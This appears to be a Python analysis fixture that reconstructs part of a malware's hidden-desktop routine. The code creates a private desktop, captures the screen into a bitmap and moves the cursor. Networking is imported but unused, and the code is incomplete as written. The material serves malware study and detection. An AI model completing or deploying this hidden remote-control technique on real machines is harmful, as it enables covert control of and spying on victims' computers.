# Static reconstruction of the operations described in article section 5 and
# screenshot 739; not recovered Server7th source. Never execute this fixture.
import ctypes
import socket
import struct

user32 = ctypes.windll.user32
gdi32 = ctypes.windll.gdi32

def desktop_worker(peer, width, height, pixels):
    desk = user32.CreateDesktopW('private_session', None, None, 0, 0x01ff, None)
    user32.SetThreadDesktop(desk)
    source = user32.GetDC(0)
    target = gdi32.CreateCompatibleDC(source)
    bitmap = gdi32.CreateCompatibleBitmap(source, width, height)
    gdi32.SelectObject(target, bitmap)
    gdi32.BitBlt(target, 0, 0, width, height, source, 0, 0, 0x00CC0020)
    gdi32.GetDIBits(target, bitmap, 0, height, pixels, None, 0)
    user32.SetCursorPos(20, 20)
